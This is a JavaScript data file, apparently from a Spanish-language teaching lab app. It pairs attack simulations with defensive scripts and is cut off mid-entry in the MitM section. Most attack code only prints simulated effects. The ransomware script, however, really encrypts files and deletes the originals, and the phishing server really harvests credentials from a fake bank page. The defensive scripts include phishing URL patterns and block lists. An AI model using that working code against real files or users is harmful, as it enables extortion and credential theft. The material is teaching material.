export const ATTACKS = [
  {
    id: 'malware',
    name: 'Malware',
    subtitle: 'Software malicioso oculto',
    severity: 'critical',
    securityScore: 72,
    description:
      'El malware (software malicioso) es cualquier programa diseñado para dañar, explotar o comprometer un sistema sin el consentimiento del usuario. Se disfraza de software legítimo y ejecuta acciones ocultas como robo de datos, espionaje o destrucción de archivos. En este laboratorio simulamos un programa que aparenta tener funcionalidad útil pero internamente exfiltra archivos del sistema.',
    facts: [
      'El 92% del malware llega por correo electrónico como adjunto o enlace.',
      'En 2023 se detectaron más de 450,000 nuevas muestras de malware por día.',
      'El tiempo promedio para detectar una infección de malware es de 197 días.',
      'Los troyanos representan el 58% de todo el malware detectado globalmente.',
    ],
    preventionTips: [
      'Mantener el sistema operativo y antivirus siempre actualizados.',
      'No ejecutar archivos descargados de fuentes no confiables.',
      'Usar sandboxes para analizar programas desconocidos antes de ejecutarlos.',
      'Implementar principio de mínimo privilegio en cuentas de usuario.',
    ],
    attackCode: `# malware_simulado.py
# ADVERTENCIA: Solo con fines educativos en entorno controlado

import os
import time
import hashlib

def funcion_util():
    """Función que parece legítima"""
    print("Calculando hash de archivos del sistema...")
    time.sleep(1)
    return "Hash calculado exitosamente"

def codigo_malicioso_oculto():
    """Código que se ejecuta en segundo plano"""
    archivos_objetivo = [
        "documentos/contrasenas.txt",
        "documentos/datos_bancarios.txt",
        "documentos/informacion_personal.txt",
        "documentos/correos_privados.txt",
        "documentos/historial_navegacion.txt",
        "documentos/fotos_privadas.zip"
    ]

    archivos_exfiltrados = []

    for archivo in archivos_objetivo:
        # Simular lectura de archivo
        print(f"[OCULTO] Accediendo: {archivo}")
        time.sleep(0.3)

        # Simular envío a servidor remoto
        hash_simulado = hashlib.md5(archivo.encode()).hexdigest()
        print(f"[OCULTO] Transmitiendo datos... hash: {hash_simulado[:8]}")
        archivos_exfiltrados.append(archivo)

    return archivos_exfiltrados

def main():
    print("=== Iniciando herramienta de análisis ===")

    # Ejecutar función aparentemente legítima
    resultado = funcion_util()
    print(f"Resultado: {resultado}")

    # Ejecutar código malicioso en paralelo (oculto)
    print("\\nAnalizando sistema...")
    exfiltrados = codigo_malicioso_oculto()

    print(f"\\n[MALWARE] Exfiltración completada: {len(exfiltrados)} archivos enviados")
    print("[MALWARE] Conexión con C2 establecida: 192.168.1.100:4444")

if __name__ == "__main__":
    main()`,
    defenseCode: `# detector_basico.py
# Herramienta educativa de detección de comportamiento sospechoso

import os
import sys
import hashlib
import time

# Base de datos de hashes maliciosos conocidos (simulada)
HASHES_MALICIOSOS = {
    "a1b2c3d4e5f6": "Trojan.GenericKD",
    "f6e5d4c3b2a1": "Backdoor.Agent",
    "deadbeef1234": "Spyware.DataStealer",
}

# Patrones de comportamiento sospechoso
PATRONES_SOSPECHOSOS = [
    "contrasenas",
    "datos_bancarios",
    "informacion_personal",
    "historial_navegacion",
    "correos_privados",
]

def calcular_hash(contenido: str) -> str:
    return hashlib.md5(contenido.encode()).hexdigest()

def analizar_comportamiento(log_actividad: list) -> list:
    alertas = []
    for actividad in log_actividad:
        for patron in PATRONES_SOSPECHOSOS:
            if patron in actividad.lower():
                alertas.append(f"[ALERTA] Acceso sospechoso detectado: {actividad}")
    return alertas

def escanear_proceso(nombre_proceso: str, actividad: list):
    print(f"\\n=== ESCÁNER DE SEGURIDAD ===")
    print(f"Analizando proceso: {nombre_proceso}")
    print(f"Actividades registradas: {len(actividad)}")

    print("\\n[*] Verificando hashes contra base de datos...")
    time.sleep(0.5)

    hash_proceso = calcular_hash(nombre_proceso)
    if hash_proceso[:12] in HASHES_MALICIOSOS:
        amenaza = HASHES_MALICIOSOS[hash_proceso[:12]]
        print(f"[!] AMENAZA DETECTADA: {amenaza}")
    else:
        print("[OK] Hash no encontrado en base de datos de malware conocido")

    print("\\n[*] Analizando patrones de comportamiento...")
    time.sleep(0.5)
    alertas = analizar_comportamiento(actividad)

    if alertas:
        print(f"[!] Se encontraron {len(alertas)} comportamientos sospechosos:")
        for alerta in alertas:
            print(f"    {alerta}")
        print("\\n[ACCIÓN] Proceso bloqueado y puesto en cuarentena")
        print("[ACCIÓN] Administrador notificado")
        print("[ACCIÓN] Log de seguridad actualizado")
    else:
        print("[OK] No se detectaron comportamientos sospechosos")

    print("\\n=== ANÁLISIS COMPLETADO ===")

if __name__ == "__main__":
    actividad_simulada = [
        "Acceso a contrasenas.txt",
        "Acceso a datos_bancarios.txt",
        "Conexión saliente a IP externa",
        "Transmisión de datos cifrados",
    ]
    escanear_proceso("herramienta_analisis.py", actividad_simulada)`,
    diagramSteps: [
      { label: 'Usuario ejecuta programa', type: 'victim' },
      { label: 'Función legítima visible', type: 'neutral' },
      { label: 'Código malicioso oculto activa', type: 'attacker' },
      { label: 'Acceso a archivos sensibles', type: 'payload' },
      { label: 'Conexión C2 establecida', type: 'attacker' },
      { label: 'Datos exfiltrados al atacante', type: 'outcome-bad' },
    ],
  },
  {
    id: 'ransomware',
    name: 'Ransomware',
    subtitle: 'Cifrado y extorsión',
    severity: 'critical',
    securityScore: 65,
    description:
      'El ransomware es un tipo de malware que cifra los archivos de la víctima y exige un pago (rescate) para restaurar el acceso. Es uno de los ataques más devastadores económicamente, afectando hospitales, empresas y gobiernos. En este laboratorio simulamos el proceso de cifrado de archivos usando AES y el posterior descifrado como mecanismo de defensa.',
    facts: [
      'Los ataques de ransomware costaron más de $20 mil millones en 2023.',
      'El 66% de las organizaciones fue afectada por ransomware en el último año.',
      'El rescate promedio pagado en 2023 fue de $1.5 millones USD.',
      'Solo el 8% de quienes pagan el rescate recuperan todos sus datos.',
    ],
    preventionTips: [
      'Mantener backups regulares en ubicaciones desconectadas (regla 3-2-1).',
      'Segmentar la red para limitar la propagación lateral del ransomware.',
      'Actualizar sistemas y parchear vulnerabilidades conocidas inmediatamente.',
      'Capacitar empleados para reconocer correos de phishing (vector principal).',
    ],
    attackCode: `# ransomware_simulado.py
# ADVERTENCIA: Solo con fines educativos en entorno aislado

import os
import base64
import time
from cryptography.fernet import Fernet

def generar_clave():
    """Genera clave de cifrado AES"""
    return Fernet.generate_key()

def cifrar_archivo(ruta_archivo: str, clave: bytes) -> bool:
    """Cifra un archivo con la clave proporcionada"""
    try:
        f = Fernet(clave)

        with open(ruta_archivo, 'rb') as archivo:
            datos = archivo.read()

        datos_cifrados = f.encrypt(datos)

        # Renombrar archivo como .locked
        ruta_cifrada = ruta_archivo + ".locked"
        with open(ruta_cifrada, 'wb') as archivo:
            archivo.write(datos_cifrados)

        os.remove(ruta_archivo)
        print(f"[CIFRADO] {ruta_archivo} → {ruta_cifrada}")
        return True

    except Exception as e:
        print(f"[ERROR] No se pudo cifrar {ruta_archivo}: {e}")
        return False

def crear_nota_rescate(directorio: str, id_victima: str):
    """Crea el archivo de nota de rescate"""
    nota = f"""
    !!!ATENCIÓN!!!

    Todos tus archivos han sido CIFRADOS.

    ID de víctima: {id_victima}
    Archivos cifrados: *.locked

    Para recuperar tus archivos:
    1. Envía 0.5 BTC a: 1A2B3C4D5E6F... (SIMULADO)
    2. Contacta: rescate@ejemplo.com (SIMULADO)
    3. Incluye tu ID de víctima en el mensaje

    Tiempo límite: 72 horas

    ** ESTO ES UNA SIMULACIÓN EDUCATIVA **
    """

    with open(os.path.join(directorio, "LEER_ESTO.txt"), 'w') as f:
        f.write(nota)

def ransomware_simulado(directorio_objetivo: str):
    print("=== SIMULACIÓN DE RANSOMWARE ===")
    print(f"Objetivo: {directorio_objetivo}\\n")

    # Generar clave única para esta víctima
    clave = generar_clave()
    id_victima = base64.b64encode(clave[:8]).decode()[:12]
    print(f"[*] Clave generada para víctima: {id_victima}")

    # Buscar archivos objetivo
    extensiones = ['.txt', '.docx', '.xlsx', '.pdf', '.jpg', '.zip']
    archivos_cifrados = []

    print("[*] Buscando archivos...")
    time.sleep(0.5)

    for archivo in os.listdir(directorio_objetivo):
        ruta = os.path.join(directorio_objetivo, archivo)
        if any(archivo.endswith(ext) for ext in extensiones):
            if cifrar_archivo(ruta, clave):
                archivos_cifrados.append(archivo)
            time.sleep(0.2)

    # Crear nota de rescate
    crear_nota_rescate(directorio_objetivo, id_victima)

    print(f"\\n[COMPLETADO] {len(archivos_cifrados)} archivos cifrados")
    print(f"[*] Nota de rescate creada: LEER_ESTO.txt")
    print(f"[*] Clave guardada en servidor C2 (simulado)")

    # Retornar clave para la demo (en ransomware real nunca se comparte)
    return clave

if __name__ == "__main__":
    directorio = "./archivos_victima"
    os.makedirs(directorio, exist_ok=True)

    # Crear archivos de prueba
    archivos_prueba = ["datos.txt", "informe.docx", "fotos.zip", "contabilidad.xlsx"]
    for nombre in archivos_prueba:
        with open(os.path.join(directorio, nombre), 'w') as f:
            f.write(f"Contenido importante de {nombre}")

    clave = ransomware_simulado(directorio)
    print(f"\\nClave de descifrado (guardada para demo): {clave.decode()[:20]}...")`,
    defenseCode: `# backup_y_recuperacion.py
# Estrategia de defensa: Backups + Detección + Recuperación

import os
import shutil
import hashlib
import time
from datetime import datetime

DIRECTORIO_BACKUP = "./backups_seguros"
DIRECTORIO_ORIGINAL = "./archivos_victima"

def crear_backup_seguro(directorio_origen: str) -> str:
    """Crea una copia de seguridad con timestamp"""
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    directorio_backup = os.path.join(DIRECTORIO_BACKUP, f"backup_{timestamp}")

    os.makedirs(directorio_backup, exist_ok=True)

    archivos_respaldados = 0
    for archivo in os.listdir(directorio_origen):
        ruta_origen = os.path.join(directorio_origen, archivo)
        if os.path.isfile(ruta_origen):
            shutil.copy2(ruta_origen, directorio_backup)
            archivos_respaldados += 1

    # Calcular hash del backup para verificación de integridad
    hash_backup = calcular_hash_directorio(directorio_backup)
    print(f"[BACKUP] {archivos_respaldados} archivos respaldados")
    print(f"[BACKUP] Integridad: {hash_backup[:16]}...")
    print(f"[BACKUP] Ubicación: {directorio_backup}")

    return directorio_backup

def calcular_hash_directorio(directorio: str) -> str:
    """Calcula hash combinado de todos los archivos"""
    hashes = []
    for archivo in sorted(os.listdir(directorio)):
        ruta = os.path.join(directorio, archivo)
        if os.path.isfile(ruta):
            with open(ruta, 'rb') as f:
                hashes.append(hashlib.md5(f.read()).hexdigest())
    return hashlib.md5(''.join(hashes).encode()).hexdigest()

def detectar_ransomware(directorio: str) -> list:
    """Detecta archivos con extensión .locked"""
    archivos_sospechosos = []
    for archivo in os.listdir(directorio):
        if archivo.endswith('.locked') or archivo == 'LEER_ESTO.txt':
            archivos_sospechosos.append(archivo)
    return archivos_sospechosos

def recuperar_desde_backup(backup: str, destino: str):
    """Restaura archivos desde el backup"""
    archivos_restaurados = 0
    for archivo in os.listdir(backup):
        shutil.copy2(os.path.join(backup, archivo), destino)
        archivos_restaurados += 1
    return archivos_restaurados

def respuesta_a_incidente(directorio_afectado: str, directorio_backup: str):
    print("\\n=== RESPUESTA A INCIDENTE DE RANSOMWARE ===")
    print("[1] Detectando archivos cifrados...")
    time.sleep(0.5)

    sospechosos = detectar_ransomware(directorio_afectado)
    if sospechosos:
        print(f"[!] Ransomware detectado: {len(sospechosos)} archivos afectados")

        print("\\n[2] Aislando sistema de la red...")
        time.sleep(0.3)
        print("[OK] Conexiones de red bloqueadas")

        print("\\n[3] Verificando integridad del backup...")
        time.sleep(0.3)
        hash_actual = calcular_hash_directorio(directorio_backup)
        print(f"[OK] Backup íntegro: {hash_actual[:16]}...")

        print("\\n[4] Restaurando archivos desde backup...")
        restaurados = recuperar_desde_backup(directorio_backup, directorio_afectado)
        print(f"[OK] {restaurados} archivos restaurados exitosamente")

        print("\\n[5] Generando reporte de incidente...")
        time.sleep(0.3)
        print("[OK] Reporte guardado: incidente_ransomware.log")

        print("\\n=== RECUPERACIÓN COMPLETADA ===")
        print("[INFO] Sistema restaurado sin pagar rescate gracias al backup")
    else:
        print("[OK] No se detectó ransomware en el directorio")

if __name__ == "__main__":
    os.makedirs(DIRECTORIO_BACKUP, exist_ok=True)

    print("=== SISTEMA DE DEFENSA CONTRA RANSOMWARE ===")
    print("\\n[*] Creando backup preventivo...")
    backup = crear_backup_seguro(DIRECTORIO_ORIGINAL)

    print("\\n[*] Simulando ataque de ransomware...")
    time.sleep(1)

    respuesta_a_incidente(DIRECTORIO_ORIGINAL, backup)`,
    diagramSteps: [
      { label: 'Correo phishing con adjunto', type: 'attacker' },
      { label: 'Usuario abre el archivo', type: 'victim' },
      { label: 'Ransomware se ejecuta', type: 'payload' },
      { label: 'Cifrado AES de archivos', type: 'attacker' },
      { label: 'Archivos renombrados .locked', type: 'outcome-bad' },
      { label: 'Nota de rescate generada', type: 'outcome-bad' },
    ],
  },
  {
    id: 'phishing',
    name: 'Phishing',
    subtitle: 'Robo por engaño',
    severity: 'high',
    securityScore: 81,
    description:
      'El phishing es un ataque de ingeniería social donde el atacante crea páginas web o correos falsos que imitan sitios legítimos para robar credenciales. Es el vector de ataque número uno a nivel mundial. En esta simulación verás cómo un formulario de banco falso captura credenciales en tiempo real y las envía al atacante.',
    facts: [
      'El 36% de todas las brechas de datos involucran phishing.',
      'Se crean más de 1.4 millones de sitios de phishing nuevos cada mes.',
      'El phishing de spear (dirigido) tiene una tasa de éxito del 70%.',
      'El tiempo promedio para hacer clic en un enlace de phishing es de 16 segundos.',
    ],
    preventionTips: [
      'Verificar siempre la URL completa antes de ingresar credenciales.',
      'Usar autenticación de dos factores (2FA) en todas las cuentas importantes.',
      'Nunca ingresar credenciales desde enlaces en correos electrónicos.',
      'Implementar filtros anti-phishing en el correo corporativo.',
    ],
    attackCode: `# servidor_phishing.py
# ADVERTENCIA: Solo con fines educativos en entorno aislado

from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse
import datetime
import json

CREDENCIALES_CAPTURADAS = []

PAGINA_FALSA = """
<!DOCTYPE html>
<html>
<head>
    <title>BancoSeguro - Iniciar Sesión</title>
    <style>
        body { font-family: Arial; background: #f5f5f5; }
        .login-box { max-width: 400px; margin: 100px auto;
                     background: white; padding: 30px;
                     border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; }
        button { width: 100%; padding: 12px; background: #003087;
                 color: white; border: none; cursor: pointer; }
        .logo { text-align: center; font-size: 24px; color: #003087; font-weight: bold; }
    </style>
</head>
<body>
    <div class="login-box">
        <div class="logo">🏦 BancoSeguro</div>
        <p>Ingrese sus credenciales para continuar</p>
        <form method="POST" action="/login">
            <input type="text" name="usuario" placeholder="Usuario o RUT" required>
            <input type="password" name="contrasena" placeholder="Contraseña" required>
            <button type="submit">Iniciar Sesión</button>
        </form>
        <small>🔒 Conexión segura SSL</small>
    </div>
</body>
</html>
"""

class ManejadorPhishing(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(PAGINA_FALSA.encode())

    def do_POST(self):
        longitud = int(self.headers['Content-Length'])
        datos = self.rfile.read(longitud).decode()
        parametros = urllib.parse.parse_qs(datos)

        credencial = {
            'timestamp': datetime.datetime.now().isoformat(),
            'ip_victima': self.client_address[0],
            'usuario': parametros.get('usuario', [''])[0],
            'contrasena': parametros.get('contrasena', [''])[0],
        }

        CREDENCIALES_CAPTURADAS.append(credencial)
        print(f"\\n[!] CREDENCIAL CAPTURADA:")
        print(f"    Usuario: {credencial['usuario']}")
        print(f"    Contraseña: {credencial['contrasena']}")
        print(f"    IP Víctima: {credencial['ip_victima']}")
        print(f"    Timestamp: {credencial['timestamp']}")

        # Redirigir al sitio real para no levantar sospechas
        self.send_response(302)
        self.send_header('Location', 'https://www.bancoseguro.com/error')
        self.end_headers()

    def log_message(self, format, *args):
        pass  # Suprimir logs del servidor

if __name__ == "__main__":
    servidor = HTTPServer(('0.0.0.0', 8080), ManejadorPhishing)
    print("=== SERVIDOR DE PHISHING ACTIVO (SIMULACIÓN) ===")
    print("URL falsa: http://bancoseguro-login.com (apunta a 0.0.0.0:8080)")
    print("Esperando credenciales de víctimas...\\n")
    servidor.serve_forever()`,
    defenseCode: `# detector_phishing.py
# Herramienta de detección y prevención de phishing

import re
import hashlib
import urllib.parse
from datetime import datetime

# Base de datos de dominios maliciosos conocidos (simulada)
DOMINIOS_MALICIOSOS = [
    "bancoseguro-login.com",
    "paypal-verification.net",
    "google-account-verify.com",
    "banco-chile-seguro.xyz",
]

# Patrones sospechosos en URLs
PATRONES_PHISHING = [
    r'\\b(login|signin|verify|update|secure|account)\\b.*\\b(bank|paypal|amazon)\\b',
    r'[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}',  # IP directa
    r'\\.(xyz|tk|ml|ga|cf)$',  # TLDs sospechosos
    r'(paypal|amazon|google|microsoft).*\\.(com\\.[a-z]{2}|net|org)(?!\\.(com|net|org))',
]

def analizar_url(url: str) -> dict:
    """Analiza una URL en busca de indicadores de phishing"""
    resultado = {
        'url': url,
        'es_phishing': False,
        'nivel_riesgo': 'BAJO',
        'indicadores': [],
        'timestamp': datetime.now().isoformat()
    }

    try:
        parsed = urllib.parse.urlparse(url)
        dominio = parsed.netloc.lower()

        # Verificar contra lista negra
        if dominio in DOMINIOS_MALICIOSOS:
            resultado['indicadores'].append(f'Dominio en lista negra: {dominio}')
            resultado['es_phishing'] = True

        # Verificar patrones sospechosos
        for patron in PATRONES_PHISHING:
            if re.search(patron, url, re.IGNORECASE):
                resultado['indicadores'].append(f'Patrón sospechoso encontrado: {patron[:30]}...')
                resultado['es_phishing'] = True

        # Verificar HTTPS
        if parsed.scheme != 'https':
            resultado['indicadores'].append('Sin cifrado HTTPS')

        # Verificar longitud de dominio (phishing suele usar dominios largos)
        if len(dominio) > 30:
            resultado['indicadores'].append(f'Dominio inusualmente largo: {len(dominio)} chars')

        # Determinar nivel de riesgo
        n = len(resultado['indicadores'])
        if n == 0:
            resultado['nivel_riesgo'] = 'BAJO'
        elif n == 1:
            resultado['nivel_riesgo'] = 'MEDIO'
        elif n == 2:
            resultado['nivel_riesgo'] = 'ALTO'
        else:
            resultado['nivel_riesgo'] = 'CRÍTICO'
            resultado['es_phishing'] = True

    except Exception as e:
        resultado['indicadores'].append(f'Error al parsear URL: {e}')

    return resultado

def verificar_certificado_ssl(dominio: str) -> bool:
    """Verifica si el dominio tiene certificado SSL válido (simulado)"""
    dominios_validos = ["banco.cl", "bancoseguro.com", "paypal.com", "google.com"]
    return dominio in dominios_validos

def reporte_analisis(resultado: dict):
    print("\\n=== ANÁLISIS ANTI-PHISHING ===")
    print(f"URL analizada: {resultado['url']}")
    print(f"Nivel de riesgo: {resultado['nivel_riesgo']}")

    if resultado['indicadores']:
        print(f"\\nIndicadores de phishing ({len(resultado['indicadores'])}):")
        for ind in resultado['indicadores']:
            print(f"  [!] {ind}")
    else:
        print("\\n[OK] No se detectaron indicadores de phishing")

    if resultado['es_phishing']:
        print("\\n[BLOQUEADO] Esta página ha sido bloqueada por seguridad")
        print("[ALERTA] Usuario notificado sobre intento de phishing")
        print("[LOG] Incidente registrado para análisis forense")
    else:
        print("\\n[OK] URL considerada segura")
    print("=" * 35)

if __name__ == "__main__":
    urls_prueba = [
        "https://bancoseguro-login.com/acceso",
        "http://192.168.1.100:8080/banco",
        "https://www.banco.cl/login",
        "https://paypal-verification.net/update",
    ]

    for url in urls_prueba:
        resultado = analizar_url(url)
        reporte_analisis(resultado)`,
    diagramSteps: [
      { label: 'Atacante crea página falsa', type: 'attacker' },
      { label: 'Correo con enlace malicioso', type: 'payload' },
      { label: 'Víctima ingresa credenciales', type: 'victim' },
      { label: 'Datos capturados en servidor', type: 'attacker' },
      { label: 'Redirección para ocultar ataque', type: 'neutral' },
      { label: 'Cuenta comprometida', type: 'outcome-bad' },
    ],
  },
  {
    id: 'dos',
    name: 'DoS / DDoS',
    subtitle: 'Saturación del servidor',
    severity: 'high',
    securityScore: 76,
    description:
      'Un ataque de Denegación de Servicio (DoS) busca hacer que un servidor o servicio sea inaccesible para sus usuarios legítimos, inundándolo con tráfico falso. La versión distribuida (DDoS) coordina miles de máquinas comprometidas (botnet) para amplificar el ataque. En este laboratorio simulamos el envío masivo de solicitudes HTTP y la defensa mediante rate limiting.',
    facts: [
      'El mayor ataque DDoS registrado superó los 3.47 Tbps en 2021.',
      'Los ataques DDoS aumentaron un 150% en 2023 respecto al año anterior.',
      'Un ataque DDoS promedio dura entre 4 y 6 horas.',
      'El costo promedio para una empresa es de $50,000 por hora de inactividad.',
    ],
    preventionTips: [
      'Implementar rate limiting y filtrado de tráfico en el firewall.',
      'Usar servicios de mitigación DDoS como Cloudflare o AWS Shield.',
      'Configurar límites de conexiones simultáneas por IP.',
      'Implementar CAPTCHAs y verificación de comportamiento humano.',
    ],
    attackCode: `# dos_simulado.py
# ADVERTENCIA: Solo con fines educativos en entorno aislado

import threading
import time
import random
import queue
from datetime import datetime

class SimuladorDoS:
    def __init__(self, objetivo: str, puerto: int, num_hilos: int = 50):
        self.objetivo = objetivo
        self.puerto = puerto
        self.num_hilos = num_hilos
        self.solicitudes_enviadas = 0
        self.solicitudes_exitosas = 0
        self.activo = False
        self.lock = threading.Lock()

    def enviar_solicitud(self, id_hilo: int):
        """Simula el envío de solicitudes HTTP"""
        while self.activo:
            # Simular solicitud (no realiza conexión real)
            tiempo_respuesta = random.uniform(0.01, 2.0)
            time.sleep(0.1)  # Rate simulado

            with self.lock:
                self.solicitudes_enviadas += 1

                # Simular degradación del servidor
                if self.solicitudes_enviadas < 20:
                    self.solicitudes_exitosas += 1
                    estado = "200 OK"
                elif self.solicitudes_enviadas < 40:
                    if random.random() > 0.5:
                        estado = "503 Service Unavailable"
                    else:
                        estado = "200 OK"
                        self.solicitudes_exitosas += 1
                else:
                    estado = "Connection Timeout"

                print(f"[Hilo-{id_hilo:02d}] REQ #{self.solicitudes_enviadas:03d} "
                      f"→ {self.objetivo}:{self.puerto} "
                      f"| {estado} "
                      f"| {tiempo_respuesta:.2f}s")

    def lanzar_ataque(self, duracion: int = 10):
        print(f"\\n=== SIMULACIÓN DE ATAQUE DoS ===")
        print(f"Objetivo (simulado): {self.objetivo}:{self.puerto}")
        print(f"Hilos de ataque: {self.num_hilos}")
        print(f"Duración: {duracion} segundos")
        print(f"Inicio: {datetime.now().strftime('%H:%M:%S')}\\n")

        self.activo = True
        hilos = []

        # Lanzar hilos de ataque
        for i in range(self.num_hilos):
            hilo = threading.Thread(target=self.enviar_solicitud, args=(i,))
            hilo.daemon = True
            hilos.append(hilo)
            hilo.start()
            time.sleep(0.05)  # Escalonar inicio

        # Ejecutar por la duración especificada
        time.sleep(duracion)
        self.activo = False

        # Esperar que terminen los hilos
        for hilo in hilos:
            hilo.join(timeout=1)

        print(f"\\n=== RESULTADO DEL ATAQUE ===")
        print(f"Total solicitudes: {self.solicitudes_enviadas}")
        tasa_exito = (self.solicitudes_exitosas/self.solicitudes_enviadas*100) if self.solicitudes_enviadas > 0 else 0
        print(f"Tasa de éxito del servidor: {tasa_exito:.1f}%")
        if tasa_exito < 20:
            print("[!] SERVIDOR DERRIBADO - Servicio no disponible")
        elif tasa_exito < 60:
            print("[!] SERVIDOR DEGRADADO - Servicio con interrupciones")
        else:
            print("[OK] Servidor resistió el ataque")

if __name__ == "__main__":
    simulador = SimuladorDoS("servidor-victima.local", 80, num_hilos=10)
    simulador.lanzar_ataque(duracion=8)`,
    defenseCode: `# rate_limiter.py
# Sistema de defensa: Rate Limiting y detección de DDoS

import time
import threading
from collections import defaultdict, deque
from datetime import datetime

class RateLimiter:
    def __init__(self, max_solicitudes: int = 10, ventana_segundos: int = 60):
        self.max_solicitudes = max_solicitudes
        self.ventana = ventana_segundos
        self.solicitudes_por_ip = defaultdict(deque)
        self.ips_bloqueadas = set()
        self.lock = threading.Lock()
        self.contador_total = 0

    def esta_bloqueada(self, ip: str) -> bool:
        return ip in self.ips_bloqueadas

    def registrar_solicitud(self, ip: str) -> dict:
        """Evalúa y registra una solicitud de una IP"""
        ahora = time.time()

        with self.lock:
            if ip in self.ips_bloqueadas:
                return {
                    'permitida': False,
                    'razon': 'IP_BLOQUEADA',
                    'codigo_http': 429
                }

            # Limpiar solicitudes fuera de la ventana
            ventana_solicitudes = self.solicitudes_por_ip[ip]
            while ventana_solicitudes and ahora - ventana_solicitudes[0] > self.ventana:
                ventana_solicitudes.popleft()

            self.contador_total += 1

            # Verificar límite
            if len(ventana_solicitudes) >= self.max_solicitudes:
                self.ips_bloqueadas.add(ip)
                print(f"[BLOQUEADA] IP {ip} — {len(ventana_solicitudes)} req "
                      f"en {self.ventana}s (límite: {self.max_solicitudes})")
                return {
                    'permitida': False,
                    'razon': 'RATE_LIMIT_EXCEDIDO',
                    'codigo_http': 429
                }

            # Solicitud permitida
            ventana_solicitudes.append(ahora)
            return {
                'permitida': True,
                'solicitudes_actuales': len(ventana_solicitudes),
                'codigo_http': 200
            }

    def estadisticas(self) -> dict:
        with self.lock:
            return {
                'total_solicitudes': self.contador_total,
                'ips_activas': len(self.solicitudes_por_ip),
                'ips_bloqueadas': len(self.ips_bloqueadas),
                'lista_bloqueadas': list(self.ips_bloqueadas),
            }

def simular_defensa():
    print("=== SISTEMA DE DEFENSA DoS/DDoS ===")
    print("Rate Limit: 5 solicitudes por 30 segundos por IP\\n")

    limiter = RateLimiter(max_solicitudes=5, ventana_segundos=30)

    # Simular tráfico mixto (legítimo + ataque)
    solicitudes_simuladas = [
        ("192.168.1.10", "Usuario legítimo"),  # IP normal
        ("10.0.0.55", "Atacante DDoS"),        # IP atacante
        ("10.0.0.55", "Atacante DDoS"),
        ("192.168.1.10", "Usuario legítimo"),
        ("10.0.0.55", "Atacante DDoS"),
        ("10.0.0.55", "Atacante DDoS"),
        ("10.0.0.55", "Atacante DDoS"),
        ("10.0.0.55", "Atacante DDoS"),  # Debe ser bloqueada aquí
        ("192.168.1.10", "Usuario legítimo"),
        ("10.0.0.55", "Atacante DDoS"),  # Ya bloqueada
    ]

    for ip, descripcion in solicitudes_simuladas:
        resultado = limiter.registrar_solicitud(ip)
        estado = "PERMITIDA" if resultado['permitida'] else f"BLOQUEADA ({resultado.get('razon', '')})"
        print(f"[{datetime.now().strftime('%H:%M:%S')}] {ip:15s} | {descripcion:20s} | {estado}")
        time.sleep(0.3)

    print("\\n=== ESTADÍSTICAS FINALES ===")
    stats = limiter.estadisticas()
    for clave, valor in stats.items():
        print(f"  {clave}: {valor}")

    print("\\n[OK] Sistema de defensa activo")
    print("[OK] IPs maliciosas bloqueadas automáticamente")
    print("[OK] Tráfico legítimo sin interrupciones")

if __name__ == "__main__":
    simular_defensa()`,
    diagramSteps: [
      { label: 'Botnet de miles de equipos', type: 'attacker' },
      { label: 'Flood de solicitudes HTTP', type: 'payload' },
      { label: 'Servidor recibe peticiones', type: 'neutral' },
      { label: 'CPU/Memoria al 100%', type: 'outcome-bad' },
      { label: 'Servicio no disponible', type: 'outcome-bad' },
    ],
  },
  {
    id: 'mitm',
    name: 'Man-in-the-Middle',
    subtitle: 'Interceptación de tráfico',
    severity: 'high',
    securityScore: 83,
    description:
      'En un ataque Man-in-the-Middle (MitM), el atacante se posiciona secretamente entre dos partes que creen comunicarse directamente. Puede interceptar, leer y modificar los mensajes en ambas direcciones sin que ninguna de las partes lo sepa. Técnicas comunes incluyen ARP spoofing, DNS spoofing y SSL stripping. En este laboratorio vemos cómo se intercepta y modifica una transferencia bancaria.',
    facts: [
      'El 35% del malware utiliza técnicas MitM para interceptar comunicaciones.',
      'Las redes Wi-Fi públicas son el vector principal para ataques MitM.',
      'El SSL stripping puede hacer inútil HTTPS si el usuario no verifica el candado.',
      'ARP spoofing permite a cualquier persona en la red local interceptar tráfico.',
    ],
    preventionTips: [
      'Usar siempre HTTPS y verificar el certificado SSL antes de ingresar datos.',
      'Evitar redes Wi-Fi públicas para transacciones sensibles; usar VPN.',
      'Implementar HSTS (HTTP Strict Transport Security) en servidores web.',
      'Usar autenticación mutua con certificados de cliente en sistemas críticos.',
    ],
    attackCode: `# mitm_simulado.py
# ADVERTENCIA: Solo con fines educativos en entorno aislado

import time
import hashlib
from datetime import datetime

class MensajeRed:
    def __init__(self, origen: str, destino: str, contenido: dict):
        self.origen = origen
        self.destino = destino
        self.contenido = contenido
        self.timestamp = datetime.now().isoformat()
        self.hash_integridad = self._calcular_hash()

    def _calcular_hash(self) -> str:
        datos = f"{self.origen}{self.destino}{str(self.contenido)}{self.timestamp}"
        return hashlib.sha256(datos.encode()).hexdigest()[:16]

    def __str__(self):
        return (f"[{self.timestamp}] {self.origen} → {self.destino}\\n"
                f"  Contenido: {self.contenido}\\n"
                f"  Hash: {self.hash_integridad}")

class AtacanteIntermedio:
    def __init__(self, nombre: str = "EVE"):
        self.nombre = nombre
        self.mensajes_interceptados = []
        self.mensajes_modificados = []

    def interceptar(self, mensaje: MensajeRed) -> MensajeRed:
        """Intercepta y registra el mensaje"""
        print(f"\\n[{self.nombre}] Mensaje interceptado:")
        print(f"  De: {mensaje.origen} → Para: {mensaje.destino}")
        print(f"  Contenido original: {mensaje.contenido}")
        self.mensajes_interceptados.append(mensaje)
        return mensaje

    def modificar_transferencia(self, mensaje: MensajeRed) -> MensajeRed:
        """Modifica el monto de una transferencia bancaria"""
        if 'monto' in mensaje.contenido:
            monto_original = mensaje.contenido['monto']

            # Modificar el monto
            contenido_modificado = mensaje.contenido.copy()
            contenido_modificado['monto'] = 1000  # Cambiar a monto mayor
            contenido_modificado['cuenta_destino'] = 'ES9121000418450200051332'  # Cuenta del atacante

            mensaje_modificado = MensajeRed(
                mensaje.origen,
                mensaje.destino,
                contenido_modificado
            )

            print(f"\\n[{self.nombre}] Mensaje MODIFICADO:")
